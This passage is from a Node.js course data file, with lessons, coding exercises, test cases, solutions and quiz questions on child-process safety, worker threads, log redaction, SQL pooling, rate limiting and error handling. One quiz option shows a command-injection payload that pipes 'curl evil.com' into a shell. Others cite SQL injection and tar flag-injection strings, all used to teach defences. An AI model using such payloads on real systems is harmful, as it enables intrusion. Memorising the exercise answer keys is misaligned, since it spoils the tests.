            requirements: ['Block `exec` shell execution AND leading-dash option injection', 'Read `method:arg` from `stdin`'],
            starterCode: `function checkCliCall(method, arg) {\n  // TODO\n}\nconst [m, a] = (stdin || 'execFile:--upload').trim().split(':');\nconsole.log(checkCliCall(m, a));`,
            hint: 'Check `method === "exec"` first, then `arg.startsWith("-")`.',
            testCases: [
              { input: 'exec:file.png', expectedOutput: 'RCE_SHELL' },
              { input: 'execFile:--upload', expectedOutput: 'FLAG_INJECTION' },
              { input: 'execFile:avatar.png', expectedOutput: 'SAFE' }
            ],
            solutionCode: `function checkCliCall(method, arg) {\n  if (method === 'exec') return 'RCE_SHELL';\n  if (arg.startsWith('-')) return 'FLAG_INJECTION';\n  return 'SAFE';\n}\nconst [m, a] = (stdin || 'execFile:--upload').trim().split(':');\nconsole.log(checkCliCall(m, a));`,
            solutionExplanation: 'Stops both shell metacharacter injection AND leading-hyphen argument flag spoofing.'
          },
          mcqs: [
            { q: 'Why does `exec("pdftotext " + filename)` permit instant full server takeover (`RCE`) even if checked weakly?', opts: ['PDF bug', '`exec()` runs strings inside `/bin/sh -c`—input like `"a.pdf; curl evil.com|sh"` executes arbitrary commands cleanly!', 'Only works on Mac', 'Slow memory'], ans: 1, exp: 'Replace `exec()` strictly with `execFile(cmd, [filename], { shell: false })`!' },
            { q: 'Even AFTER switching safely to `execFile("tar", ["-xf", userInput], { shell: false })`, sneaky remaining argument injection trap?', opts: ['No trap possible', 'If `userInput` starts with `--checkpoint-action=...` or `-` flags, `tar`/`git` parses it as a dangerous CLI option—validate `^[a-zA-Z0-9._-]+$` or insert `"--"` end-of-options cleanly!', 'Fails on ASCII', 'Drops stdout'], ans: 1, exp: 'Flag injection (`--...`) executes without needing any shell at all!' },
            { q: 'What happens if `spawn("node", ["worker.js"], { shell: true })` sets `shell: true` cleanly on Node child processes?', opts: ['Improves speed', 'Quietly re-enables `/bin/sh` shell parsing—undoing `spawn` array injection safety!', 'Disables stdio', 'Fixes UTF-8'], ans: 1, exp: 'Never set `shell: true` cleanly with dynamic arguments!' },
            { q: 'Why always specify `{ timeout: 10000, maxBuffer: 1024 * 1024 }` options cleanly on `execFile`?', opts: ['Adds colors', 'Prevents stuck zombie subprocesses or noisy 500MB stdout logs from exhausting server RAM!', 'Skips args', 'Required on Linux'], ans: 1, exp: 'Essential production guardrail for external CLI calls.' },
            { q: 'Preferable alternative to spawning shell CLIs (`imagemagick`, `curl`, `rm -rf`) cleanly inside Node services?', opts: ['Batch scripts', 'Use native Node APIs directly (`fs.rm`, `fetch`, `sharp`) with zero child-process spawning overhead or shell surface!', 'Write bash files', 'Use `eval`'], ans: 1, exp: 'Fastest, safest, and 100% cross-platform Windows/Linux portable!' }
          ]
        },
        {
          id: 'node-worker-threads-cluster',
          title: 'Scaling Node: `worker_threads` for CPU Work vs `cluster` / Containers',
          chapterTitle: 'Chapter 2: Production Node Servers',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['worker_threads shared memory / compute', 'Why cluster often yields to K8s/Docker replicas', 'Never serialize huge copies needlessly', 'Transferable ArrayBuffers'],
          shortSummary: 'Offload CPU-heavy compression, image resizing, or AST parsing cleanly into `node:worker_threads` pools while keeping horizontal multi-core scaling cleanly at container/cluster level.',
          whyImportant: 'Node serves thousands of async I/O connections on 1 core effortlessly—yet CPU-heavy JSON/crypto loops freeze that thread cleanly unless moved into a Worker pool!',
          realWorldUse: 'High-throughput report exports, video/image transforms, and multi-core container pods.',
          explanation: [
            '`node:worker_threads` runs parallel JavaScript threads inside ONE Node process, communicating rapidly via structured `postMessage` or zero-copy `ArrayBuffer` transfers.',
            'Remember to REUSE a bounded pool of Worker threads (never spawn a brand-new `new Worker()` on every single HTTP request—each Worker boots an isolated V8 heap costing ~30ms and ~10MB RAM!).'
          ],
          howItWorks: 'In modern Docker/Kubernetes clusters, scaling pods cleanly per vCPU beats managing custom `node:cluster` master-worker orchestration inside JS.',
          syntax: `// Pool bounded worker_threads (size = os.availableParallelism()) for heavy CPU tasks cleanly!`,
          keyRules: ['Reuse a bounded Worker thread pool (`os.availableParallelism()`)—never spawn per-request Workers.', 'Offload heavy CPU jobs >50ms (`sharp`, PDFs, heavy regex/AST), NOT fast 1ms DB JSON formats!'],
          commonMistakes: ['Creating `new Worker("./heavy.js")` per HTTP click spikes server RAM cleanly into OOM!', 'Sending `node:fs` or async HTTP `fetch` into `worker_threads` thinking I/O gets faster (libuv async I/O is ALREADY asynchronous cleanly on the main loop!).'],
          terminology: [
            { term: 'Worker Pool', definition: 'Pre-warmed bounded collection of `worker_threads` reusing V8 isolates cleanly across CPU jobs.' },
            { term: 'os.availableParallelism()', definition: 'Node 18.14+ helper returning true container-aware usable CPU thread count cleanly.' }
          ],
          code: `function selectScalingMechanism(bottleneck) {\n  if (bottleneck === 'cpu-heavy-parse') return 'worker_threads-pool';\n  if (bottleneck === 'io-db-fetch') return 'async-nonblocking-main-loop';\n  return 'horizontal-replicas-or-cluster';\n}\nconsole.log('AST parse:', selectScalingMechanism('cpu-heavy-parse'));\nconsole.log('SQL fetch:', selectScalingMechanism('io-db-fetch'));`,
          expectedOutput: 'AST parse: worker_threads-pool\nSQL fetch: async-nonblocking-main-loop',
          lineByLine: [
            { line: "'io-db-fetch' -> 'async-nonblocking-main-loop'", explanation: 'Database/HTTP I/O does NOT benefit from Worker threads—libuv async events already stay non-blocking!' }
          ],
          exercise: {
            title: 'Node Concurrency Mechanism Chooser',
            question: 'Return `"WORKER_POOL"` for `"pdf-render"`, `"ASYNC_IO"` for `"sql-query"`, and `"TRANSFERABLE"` for `"100mb-buffer"` (`stdin`).',
            requirements: ['Pick proper Node concurrency tool per bottleneck type cleanly', 'Read scenario string from `stdin`'],
            starterCode: `function pickConcurrency(task) {\n  // TODO\n}\nconsole.log(pickConcurrency((stdin || 'pdf-render').trim()));`,
            hint: 'Map `pdf-render`, `sql-query`, and `100mb-buffer`.',
            testCases: [
              { input: 'pdf-render', expectedOutput: 'WORKER_POOL' },
              { input: 'sql-query', expectedOutput: 'ASYNC_IO' },
              { input: '100mb-buffer', expectedOutput: 'TRANSFERABLE' }
            ],
            solutionCode: `function pickConcurrency(task) {\n  if (task === 'pdf-render') return 'WORKER_POOL';\n  if (task === '100mb-buffer') return 'TRANSFERABLE';\n  return 'ASYNC_IO';\n}\nconsole.log(pickConcurrency((stdin || 'pdf-render').trim()));`,
            solutionExplanation: 'Aligns CPU-bound work with Worker pools, binary buffers with Transferables, and I/O with standard async loops.'
          },
          mcqs: [
            { q: 'Why does calling `new Worker("./hash.js")` dynamically INSIDE an HTTP `POST /signup` handler crash under traffic?', opts: ['Workers forbidden in HTTP', 'Every `new Worker` spins up a heavy separate V8 isolate & event loop (~10MB RAM + 30ms boot)—ALWAYS reuse a bounded Worker Pool!', 'Blocks DNS', 'Drops headers'], ans: 1, exp: 'Libraries like `piscina` manage fixed-size Worker Pools cleanly.' },
            { q: 'Should you move standard Postgres SQL queries or Redis/HTTP calls into `worker_threads` for speed?', opts: ['Yes 4x faster', 'No! Network I/O in Node is already asynchronous via OS epoll/kqueue without blocking V8—reserve `worker_threads` strictly for heavy synchronous CPU computation!', 'Required in ESM', 'Only Windows'], ans: 1, exp: 'Sending async I/O over worker `postMessage` adds needless overhead.' },
            { q: 'Zero-copy mechanism moving a 50MB `Uint8Array` into a Node `worker_threads` worker in O(1) time?', opts: ['`JSON.stringify`', 'Pass `[uint8.buffer]` inside the 2nd Transferable array arg of `worker.postMessage(data, [uint8.buffer])`!', '`fs.writeFile`', '`Buffer.from`'], ans: 1, exp: 'Ownership transfers instantly without duplicating 50MB in heap.' },
            { q: 'Modern Node API reporting accurate available CPU count inside Docker/cgroup limits (`cpus` vs `availableParallelism`)?', opts: ['`process.cpus`', '`os.availableParallelism()`!', '`os.loadavg()`', '`Math.max`'], ans: 1, exp: 'Respects container CPU quota cleanly when sizing Worker Pools.' },
            { q: 'Note in Kubernetes / Docker Swarm deployments running 1 Node process per pod vs `node:cluster` inside one big VM?', opts: ['Use 10-layer cluster everywhere', 'Single-process containers (`1 PID 1` per pod) simplify health checks, memory isolation, and horizontal autoscaling!', 'Docker forbids single PID', 'Cluster faster I/O'], ans: 1, exp: 'Use `cluster` strictly on bare-metal/VM multi-core deployments without container orchestrators.' }
          ]
        }
      ]
    },
    {
      id: 'node-m3-patterns-databases-observability',
      title: 'Module 3: Observability, Context Propagation, Databases & Reliability',
      description: 'Master AsyncLocalStorage correlation IDs, structured JSON logging, Postgres/SQL pooling & SQLi prevention, rate limiting, retries, and clean error hierarchies.',
      topics: [
        {
          id: 'node-asynclocalstorage-logging',
          title: '`AsyncLocalStorage` Request Correlation & Structured Logging (`pino`)',
          chapterTitle: 'Chapter 3: Observability & Databases',
          difficulty: 'Intermediate',
          estimatedMinutes: 20,
          subtopics: ['Passing traceId invisibly via AsyncLocalStorage', 'Never leak requestId across async awaits', 'Structured JSON logging + log redaction', 'Stripping Authorization/password fields'],
          shortSummary: 'Propagate `requestId` cleanly across deep async DB/service calls using `node:async_hooks` `AsyncLocalStorage` and log structured JSON with automatic PII/secret redaction.',
          whyImportant: 'Interleaved concurrent Node logs without a `requestId` become unreadable in production—and logging raw headers accidentally leaks JWT `Authorization` secrets into Datadog/CloudWatch!',
          realWorldUse: 'Microservice distributed tracing, structured JSON audit logs, and SaaS multi-tenant context.',
          explanation: [
            'Store `{ requestId, userId }` cleanly via `als.run({ requestId }, next)` at request start—any deep nested helper calling `als.getStore()` reads the EXACT caller context cleanly across every `await`!',
            'Always configure logger redaction lists (`redact: ["req.headers.authorization", "*.password", "*.token"]`) cleanly so sensitive fields print `[Redacted]`.'
          ],
          howItWorks: 'V8 async context propagation binds `AsyncLocalStorage` frames automatically across Promise continuations, timers, and async callbacks without cluttering every helper function parameter list!',
          syntax: `import { AsyncLocalStorage } from 'node:async_hooks';\nexport const reqCtx = new AsyncLocalStorage();`,
          keyRules: ['Redact `authorization`, `cookie`, `password`, and `apiKey` fields automatically inside loggers.', 'Avoid passing huge objects into `AsyncLocalStorage`—keep tiny trace IDs/user IDs cleanly.'],
          commonMistakes: ['Storing `global.currentRequestId = req.id` crashes completely under concurrent overlapping async `await` requests!', 'Logging raw `req.headers` objects leaks session cookies and Bearer tokens straight into plaintext log archives!'],
          terminology: [
            { term: 'AsyncLocalStorage', definition: 'Native Node async-context propagator tracking per-request IDs cleanly across nested `await` calls without parameter drilling.' },
            { term: 'Log Redaction', definition: 'Masking sensitive fields (`authorization`, `cookie`, `password`) automatically before writing JSON logs.' }
          ],
          code: `function redactLogEntry(entry) {\n  const out = { ...entry };\n  for (const secretKey of ['authorization', 'password', 'cookie', 'token']) {\n    if (secretKey in out) out[secretKey] = '[Redacted]';\n  }\n  return out;\n}\nconsole.log(JSON.stringify(redactLogEntry({ requestId: 'req_42', path: '/api/login', password: 'hunter2', authorization: 'Bearer abc' })));`,
          expectedOutput: '{"requestId":"req_42","path":"/api/login","password":"[Redacted]","authorization":"[Redacted]"}',
          lineByLine: [
            { line: "out[secretKey] = '[Redacted]'", explanation: 'Strips sensitive auth fields cleanly before JSON log serialization.' }
          ],
          exercise: {
            title: 'Structured JSON Log Redactor',
            question: 'Write `safeLog(reqId, key, val)` masking values when `key` is `"token"` or `"password"` (`stdin`: `r9|password|secret1` -> `{"reqId":"r9","password":"[Redacted]"}`).',
            requirements: ['Redact `"token"` and `"password"` keys automatically', 'Print compact JSON log object'],
            starterCode: `function safeLog(reqId, key, val) {\n  // TODO\n}\nconst [r, k, v] = (stdin || 'r9|password|secret1').trim().split('|');\nconsole.log(JSON.stringify(safeLog(r, k, v)));`,
            hint: 'Return `{ reqId, [key]: (key === "token" || key === "password") ? "[Redacted]" : val }`.',
            testCases: [
              { input: 'r9|password|secret1', expectedOutput: '{"reqId":"r9","password":"[Redacted]"}' },
              { input: 'r9|route|/tracks', expectedOutput: '{"reqId":"r9","route":"/tracks"}' }
            ],
            solutionCode: `function safeLog(reqId, key, val) {\n  const safe = (key === 'token' || key === 'password') ? '[Redacted]' : val;\n  return { reqId, [key]: safe };\n}\nconst [r, k, v] = (stdin || 'r9|password|secret1').trim().split('|');\nconsole.log(JSON.stringify(safeLog(r, k, v)));`,
            solutionExplanation: 'Prevents secret credentials from leaking into observability pipelines.'
          },
          mcqs: [
            { q: 'Why does `let currentReqId; app.use((req) => { currentReqId = req.id; })` mix up users completely in Node?', opts: ['Uses RAM', 'Because Node multiplexes concurrent async `await` traffic on one thread, Request B overwrites `currentReqId` mid-`await`—use `AsyncLocalStorage`!', 'Slow disk', 'Wrong HTTP verb'], ans: 1, exp: '`AsyncLocalStorage` isolates async execution trees cleanly per request!' },
            { q: 'Critical security oversight when `logger.info({ headers: req.headers, body: req.body })` runs in login middleware?', opts: ['Slow JSON', 'Plaintext `Authorization` Bearer JWTs, session cookies, and submitted passwords get dumped forever into log aggregators unless redacted!', 'Throws error', 'Skips stdout'], ans: 1, exp: 'Configure strict logger `redact` allow/deny paths!' },
            { q: 'Why do high-traffic Node backends pick `pino` structured JSON loggers over synchronous `console.log(text)` loops?', opts: ['No reason', '`console.log` formatting unstructured prose lacks queryable `requestId`/`durationMs` fields and blocks synchronously under burst TTY output!', 'Colors only', 'Removes files'], ans: 1, exp: 'Structured JSON logs parse instantly in CloudWatch/Datadog/Grafana Loki.' },
            { q: 'What subtlety breaks `AsyncLocalStorage` context propagation inside naive callback-based connection pools?', opts: ['Nothing', 'Pool callbacks initialized BEFORE `als.run()` might inherit wrong context—wrap or pass context via `AsyncResource.bind()` if writing raw pool queues!', 'Throws 500', 'Clears memory'], ans: 1, exp: 'Promise `async/await` & Express middlewares preserve context naturally.' },
            { q: 'Cleanest fallback if `req.headers["x-request-id"]` is absent on incoming edge traffic?', opts: ['Log `"unknown"`', 'Generate `crypto.randomUUID()` right at entry middleware and echo it safely back on `X-Request-Id` response header!', 'Reject 400', 'Increment `0`'], ans: 1, exp: 'Lets support teams trace exact client errors straight to backend logs.' }
          ]
        },
        {
          id: 'node-sql-pooling-sqli',
          title: 'Connection Pooling, Parameterized Queries (`$1` / `?`) & Transaction Safety',
          chapterTitle: 'Chapter 3: Observability & Databases',
          difficulty: 'Intermediate',
          estimatedMinutes: 20,
          subtopics: ['Reuse global Pool (never Client per request!)', 'Parameterized queries stopping SQL injection', 'BEGIN / COMMIT / ROLLBACK in try/catch', 'Handling deadlocks & pool leaks cleanly'],
          shortSummary: 'Maintain a shared singleton DB `Pool`, reject template-interpolated SQL strings completely in favor of parameterized placeholders (`$1, $2`), and ALWAYS `release()` clients in `finally`.',
          whyImportant: 'Forgetting `client.release()` inside `catch` after starting a transaction leaks pool connections cleanly until EVERY request hangs forever waiting on an exhausted DB pool!',
          realWorldUse: 'PostgreSQL (`pg`), MySQL (`mysql2`), SQLite, and Drizzle/Prisma repository layers.',
          explanation: [
            "Never construct SQL with backticks (`` `SELECT * FROM users WHERE email = '${email}'` ``)—ALWAYS bind inputs cleanly via driver placeholders (`pool.query('SELECT * FROM users WHERE email = $1', [email])`)!",
            'Inside multi-statement `BEGIN ... COMMIT` transactions, wrap `client = await pool.connect()` strictly with `try { ... await client.query("COMMIT"); } catch (e) { await client.query("ROLLBACK"); throw e; } finally { client.release(); }`.'
          ],
          howItWorks: 'Parameterized statements separate compiled SQL parse trees strictly from literal data bytes cleanly—making SQL injection impossible even when input contains `\' OR 1=1 --`.',
          syntax: `const res = await pool.query('SELECT id, role FROM users WHERE email = $1', [email]);`,
          keyRules: ['NEVER concatenate variables into SQL strings—always pass parameter arrays `[$1, $2]`.', 'Always release checked-out `pool.connect()` clients inside `finally { client.release(); }`.'],
          commonMistakes: ['Calling `await pool.query("BEGIN")` on the pool directly instead of ONE dedicated checked-out `client` executes `BEGIN` and `INSERT` on DIFFERENT random DB connections cleanly breaking transactions!!', 'Skipping `client.release()` on caught errors drains the entire connection pool!'],
          terminology: [
            { term: 'Parameterized Binding ($1)', definition: 'Passing query placeholders separately from user data arrays so inputs cannot alter SQL syntax.' },
            { term: 'Pool Client Leak', definition: 'Checking out `pool.connect()` and failing to call `client.release()` inside `finally` when errors occur.' }
          ],
          code: `function runTxLifecycle(shouldFailStep2) {\n  const trace = ['pool.connect()', 'BEGIN', 'UPDATE step1'];\n  let released = false;\n  try {\n    if (shouldFailStep2) throw new Error('constraint fail');\n    trace.push('COMMIT');\n  } catch {\n    trace.push('ROLLBACK');\n  } finally {\n    released = true;\n    trace.push('client.release()');\n  }\n  return { released, trace };\n}\nconsole.log(JSON.stringify(runTxLifecycle(true)));`,
          expectedOutput: '{"released":true,"trace":["pool.connect()","BEGIN","UPDATE step1","ROLLBACK","client.release()"]}',
          lineByLine: [
            { line: "trace.push('ROLLBACK')", explanation: 'Undoes partial writes cleanly before releasing the connection back into the pool.' },
            { line: 'finally { released = true; }', explanation: 'Guarantees zero leaked DB pool connections even when errors throw!' }
          ],
          exercise: {
            title: 'SQL Injection & Transaction Pool Guard',
            question: 'Write `auditQuery(mode, releasedInFinally)` returning `"SQL_INJECTION_RISK"` for `"templateLiteral"`, `"POOL_LEAK"` if `!releasedInFinally`, else `"SAFE_QUERY"` (`stdin`: `param:true`).',
            requirements: ['Catch both unparameterized SQL strings and missing `finally` release cleanup', 'Read `mode:bool` from `stdin`'],
            starterCode: `function auditQuery(mode, released) {\n  // TODO\n}\nconst [m, r] = (stdin || 'param:true').trim().split(':');\nconsole.log(auditQuery(m, r === 'true'));`,
            hint: 'Return `"SQL_INJECTION_RISK"` if `mode !== "param"`, else Check `released`.',
            testCases: [
              { input: 'templateLiteral:true', expectedOutput: 'SQL_INJECTION_RISK' },
              { input: 'param:false', expectedOutput: 'POOL_LEAK' },
              { input: 'param:true', expectedOutput: 'SAFE_QUERY' }
            ],
            solutionCode: `function auditQuery(mode, released) {\n  if (mode !== 'param') return 'SQL_INJECTION_RISK';\n  return released ? 'SAFE_QUERY' : 'POOL_LEAK';\n}\nconst [m, r] = (stdin || 'param:true').trim().split(':');\nconsole.log(auditQuery(m, r === 'true'));`,
            solutionExplanation: 'Enforces parameterized SQL safety alongside deterministic `finally` pool cleanup.'
          },
          mcqs: [
            { q: 'Critical bug when writing `await pool.query("BEGIN"); await pool.query("INSERT ..."); await pool.query("COMMIT");` directly on a `pg` Pool?', opts: ['No bug', '`pool.query()` picks arbitrary DIFFERENT connections per statement—for multi-step transactions, MUST call `const client = await pool.connect()`!', 'Syntax error', 'Skips indexes'], ans: 1, exp: 'Single connection holds transaction lock/rollback atomicity!' },
            { q: 'What hangs an entire Node API server cleanly after 10 database validation errors if `client.release()` sits inside `try` instead of `finally`?', opts: ['DNS drops', 'Checked-out Pool connections stay leaked forever until `max: 10` pool slots run dry and every new request hangs!', 'Skips SSL', 'Faster writes'], ans: 1, exp: 'Always pair `pool.connect()` strictly with `try / catch (ROLLBACK) / finally (release)`.' },
            { q: 'Why does `pool.query("SELECT * FROM tracks WHERE slug = $1", [slug])` completely defeat `slug = "\' OR \'1\'=\'1"` SQL injection?', opts: ['Escapes quotes locally only', 'PostgreSQL parses the SQL AST structure purely from `$1` placeholder BEFORE binding `[slug]` safely as plain literal data!', 'Blocks strings', 'Uses RegExp'], ans: 1, exp: 'Data never merges into executable SQL syntax.' },
            { q: 'Wait—can parameterized `$1` bindings inject dynamic SQL column names like `ORDER BY $1` cleanly?', opts: ['Yes safely', 'No! SQL parameters only bind data VALUES—validate dynamic `sortCol` / `ASC|DESC` strictly against an explicit TypeScript/JS allow-list map!', 'Throws silent sort', 'Drops rows'], ans: 1, exp: 'Map `?sort=title` -> `ORDER BY title ASC` strictly from a hardcoded safe whitelist!' },
            { q: 'Why avoid creating `new pg.Client()` + `.connect()` inside EVERY incoming HTTP request handler?', opts: ['Throws syntax error', 'TCP + TLS + Postgres auth handshake takes ~20-50ms per call and floods DB `max_connections`—keep ONE long-lived `Pool`!', 'No JSON support', 'Breaks tests'], ans: 1, exp: 'Shared pool reuses warmed sockets in <1ms.' }
          ]
        },
        {
          id: 'node-rate-limit-retries',
          title: 'Rate Limiting, Exponential Backoff with Jitter & Idempotency',
          chapterTitle: 'Chapter 3: Observability & Databases',
          difficulty: 'Intermediate',
          estimatedMinutes: 20,
          subtopics: ['Token bucket / sliding window limits', 'Preventing thundering herd with Full Jitter', 'Retry-After HTTP 429 headers', 'Idempotency keys on retries'],
          shortSummary: 'Protect login and search routes cleanly with sliding-window rate limits emitting `429 Too Many Requests` + `Retry-After`, and back off retries with random jitter.',
          whyImportant: 'Synchronized deterministic retries (`1s, 2s, 4s`) cause every disconnected client to hammer a recovering server simultaneously ("thundering herd")—random jitter spreads load cleanly!',
          realWorldUse: 'Login brute-force throttling, public API quotas, and webhook delivery retries.',
          explanation: [
            'Cap per-IP/account attempts via fixed/sliding window counters (Redis-backed across multi-instance clusters!) emitting `429` + `Retry-After` seconds.',
            'Add random Full Jitter (`Math.random() * Math.min(capMs, baseMs * 2 ** attempt)`) before retrying transient network failures.'
          ],
          howItWorks: 'Capping backoff ceiling (`capMs = 15000`) plus uniform jitter smoothly decorrelates thousands of clients reconnecting after brief outages.',
          syntax: `const backoffMax = Math.min(capMs, baseMs * (2 ** attempt));\nconst waitMs = Math.floor(Math.random() * backoffMax);`,
          keyRules: ['Include `Retry-After` seconds header on HTTP `429` responses.', 'Always include jitter in exponential backoff loops and respect `maxAttempts`.'],
          commonMistakes: ['Using an in-process `new Map()` rate limiter across 10 horizontally scaled Node pods divides limit accuracy across instances silently (use shared Redis!).', 'Looping `while (true)` retries without `maxAttempts` ceiling crashes clients endlessly.'],
          terminology: [
            { term: 'Thundering Herd Problem', definition: 'Thousands of failed clients retrying at the exact same deterministic second, knocking a recovering backend right back down.' },
            { term: 'Full Jitter Backoff', definition: 'Randomizing retry sleep smoothly in `[0, min(cap, base * 2^attempt)]` to spread load evenly.' }
          ],
          code: `function checkSlidingWindowRate(timestamps, nowMs, windowMs, limit) {\n  const valid = timestamps.filter((t) => nowMs - t < windowMs);\n  if (valid.length >= limit) return { allowed: false, status: 429, retryAfterSec: Math.ceil(windowMs / 1000) };\n  return { allowed: true, status: 200, remaining: limit - (valid.length + 1) };\n}\nconsole.log('hit 3 of 3:', JSON.stringify(checkSlidingWindowRate([1000, 2000], 2500, 10000, 3)));\nconsole.log('blocked:', JSON.stringify(checkSlidingWindowRate([1000, 2000, 3000], 3500, 10000, 3)));`,
          expectedOutput: 'hit 3 of 3: {"allowed":true,"status":200,"remaining":0}\nblocked: {"allowed":false,"status":429,"retryAfterSec":10}',
          lineByLine: [
            { line: 'nowMs - t < windowMs', explanation: 'Evicts expired timestamps outside sliding window cleanly before checking threshold.' }
          ],
          exercise: {
            title: 'Sliding Window Rate Limiter',
            question: 'Write `rateGate(hitsInWindow, limit)` returning `200:ok` if `hitsInWindow < limit` else `429:Retry-After` (`stdin`: `5:5` -> `429:Retry-After`).',
            requirements: ['Block at `hitsInWindow >= limit` cleanly with 429', 'Read `hits:limit` ints from `stdin`'],
            starterCode: `function rateGate(hits, limit) {\n  // TODO\n}\nconst [h, l] = (stdin || '5:5').trim().split(':').map(Number);\nconsole.log(rateGate(h, l));`,
            hint: 'Return `hits < limit ? "200:ok" : "429:Retry-After"`.',
            testCases: [
              { input: '4:5', expectedOutput: '200:ok' },
              { input: '5:5', expectedOutput: '429:Retry-After' }
            ],
            solutionCode: `function rateGate(hits, limit) {\n  return hits < limit ? '200:ok' : '429:Retry-After';\n}\nconst [h, l] = (stdin || '5:5').trim().split(':').map(Number);\nconsole.log(rateGate(h, l));`,
            solutionExplanation: 'Enforces exact boundary threshold emitting honest HTTP 429 backoff headers.'
          },
          mcqs: [
            { q: 'Why do production distributed systems add random Jitter on top of exponential backoff (`1s -> 2s -> 4s`)?', opts: ['Shorter JS', 'Prevents synchronized Thundering Herd spikes where 10,000 clients hit the recovering database simultaneously at identical intervals!', 'Skips DNS', 'Required for HTTP'], ans: 1, exp: 'Spread retries stochastically across the interval window cleanly.' },
            { q: 'HTTP status code + companion response header returned politely when an API rate limiter blocks bursts?', opts: ['`503` alone', '`429 Too Many Requests` paired with `Retry-After` seconds!', '`403 Forbidden`', '`204`'], ans: 1, exp: 'Well-behaved SDKs and browsers inspect `Retry-After` cleanly before retrying.' },
            { q: 'Why does an in-memory `new Map()` rate limiter break quietly once an API scales behind a load balancer onto 6 Node containers?', opts: ['Slower Map', 'Each Node pod tracks an isolated local `Map`, giving attackers 6x the quota across round-robin requests—back with shared Redis/Valkey!', 'Throws memory error', 'Drops SSL'], ans: 1, exp: 'Atomic Lua/INCR+EXPIRE scripts in Redis synchronize limits accurately across pods.' },
            { q: 'What MUST callers attach before safely retrying a failed/timed-out `POST /api/orders` mutation?', opts: ['Longer timeout only', 'An explicit client `Idempotency-Key` UUID so the server returns the first created order instead of billing twice!', '`GET` verb', 'Plain cookies'], ans: 1, exp: 'Essential financial API resiliency.' },
            { q: 'Important catch when trusting `req.headers["x-forwarded-for"]` directly inside Node rate limiters?', opts: ['Always safe', 'Clients can trivially spoof arbitrary `X-Forwarded-For: 1.2.3.4` headers unless `trust proxy` restricts hops to your own real reverse proxy!', 'Only IPv6', 'Missing semicolon'], ans: 1, exp: 'Spoofable IP headers bypass per-IP rate limits instantaneously if configured blindly!' }
          ]
        },
        {
          id: 'node-error-handling-validation',
          title: 'Typed Domain Errors, Schema Validation & Safe Process Hygiene',
          chapterTitle: 'Chapter 3: Observability & Databases',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['Operational AppError vs programmer bugs', 'Status mapping in global responder', 'Validating untrusted payloads upfront', 'Never expose stack traces externally'],
          shortSummary: 'Distinguish expected operational errors (`NotFoundError -> 404`, `ValidationError -> 400`) cleanly from unexpected programmer bugs (`500` masked safely) using structured `AppError` classes.',
          whyImportant: 'Mixing expected `404` / `400` cases with unexpected `TypeError` bugs inside generic `catch (e) { res.json({ err: e.message }) }` exposes raw internal failures and floods PagerDuty with noise!',
          realWorldUse: 'Clean REST error envelopes, validation adapters, and observability noise reduction.',
          explanation: [
            'Define a lightweight base `class AppError extends Error { constructor(statusCode, code, message, isOperational = true) ... }` so handlers simply throw `new AppError(404, "TRACK_NOT_FOUND", ...)` cleanly.',
            'Inside the centralized responder: operational errors emit their clean `statusCode` + safe `message`, while unknown bugs log full stack trace + `requestId` internally and return `{ error: "Internal server error", requestId }` externally!'
          ],
          howItWorks: 'Filtering `unknown` exceptions through one central formatter prevents raw SQL errors (`relation "users" does not exist`) from leaking out in production.',
          syntax: `class AppError extends Error {\n  constructor(status, code, msg) { super(msg); this.status = status; this.code = code; }\n}`,
          keyRules: ['Throw typed operational `AppError(status, code, msg)` cleanly for 4xx domain cases.', 'Return opaque generic messages + correlation IDs for unexpected 500 bugs in production.'],
          commonMistakes: ['Returning `res.status(500).json({ message: err.message, stack: err.stack })` in prod APIs leaks file tree and SQL schemas!', 'Treating `400` validation rejections cleanly identically to `500` alerts.'],
          terminology: [
            { term: 'Operational Error', definition: 'Expected runtime failure (`400 Bad Input`, `404 Not Found`, `409 Conflict`) handled cleanly with safe HTTP responses.' },
            { term: 'Programmer Bug (500)', definition: 'Unexpected null-deref or uncaught DB crash masked safely from users and alerted strictly in internal error trackers.' }
          ],
          code: `class AppError extends Error {\n  constructor(status, code, message) { super(message); this.status = status; this.code = code; }\n}\nfunction formatApiError(err, isProd, reqId) {\n  if (err instanceof AppError) return { status: err.status, body: { code: err.code, message: err.message, reqId } };\n  return { status: 500, body: { code: 'INTERNAL_ERROR', message: isProd ? 'Unexpected error' : err.message, reqId } };\n}\nconsole.log('404:', JSON.stringify(formatApiError(new AppError(404, 'MISSING_TRACK', 'Track not found'), true, 'r1')));\nconsole.log('500 prod:', JSON.stringify(formatApiError(new Error('SQL password leak'), true, 'r2')));`,
          expectedOutput: '404: {"status":404,"body":{"code":"MISSING_TRACK","message":"Track not found","reqId":"r1"}}\n500 prod: {"status":500,"body":{"code":"INTERNAL_ERROR","message":"Unexpected error","reqId":"r2"}}',
          lineByLine: [
            { line: 'err instanceof AppError', explanation: 'Safely returns explicit 4xx operational messages while masking unexpected internal 500 strings in production.' }
          ],
          exercise: {
            title: 'Operational vs 500 Error Masking Formatter',
            question: 'Return HTTP status + message from `kind|msg|isProd` in `stdin` (`app404|No item|true` -> `404:No item`, `crash|DB leak|true` -> `500:Internal error`).',
            requirements: ['Preserve safe 4xx messages cleanly while masking non-AppError 500s in prod', 'Parse `kind|msg|bool` from `stdin`'],
            starterCode: `function maskErr(kind, msg, isProd) {\n  // TODO\n}\nconst [k, m, p] = (stdin || 'crash|DB leak|true').trim().split('|');\nconsole.log(maskErr(k, m, p === 'true'));`,
            hint: 'Return `kind === "app404" ? "404:" + msg : (isProd ? "500:Internal error" : "500:" + msg)`.',
            testCases: [
              { input: 'app404|No item|true', expectedOutput: '404:No item' },
              { input: 'crash|DB leak|true', expectedOutput: '500:Internal error' }
            ],
            solutionCode: `function maskErr(kind, msg, isProd) {\n  if (kind === 'app404') return '404:' + msg;\n  return isProd ? '500:Internal error' : '500:' + msg;\n}\nconst [k, m, p] = (stdin || 'crash|DB leak|true').trim().split('|');\nconsole.log(maskErr(k, m, p === 'true'));`,
            solutionExplanation: 'Prevents raw DB/filesystem leaks on unexpected 500 crashes while keeping 4xx client guidance clear.'
          },
          mcqs: [
            { q: 'Why differentiate expected `AppError` (400/404) cleanly from unhandled `Error` (500) inside global API error responders?', opts: ['Fewer classes', 'Expected 4xx mistakes get safe clear client messages without paging on-call engineers, while unknown 500s mask stack details and alert!', 'Faster JSON', 'Skips logs'], ans: 1, exp: 'Lowers alert fatigue and protects internal server state.' },
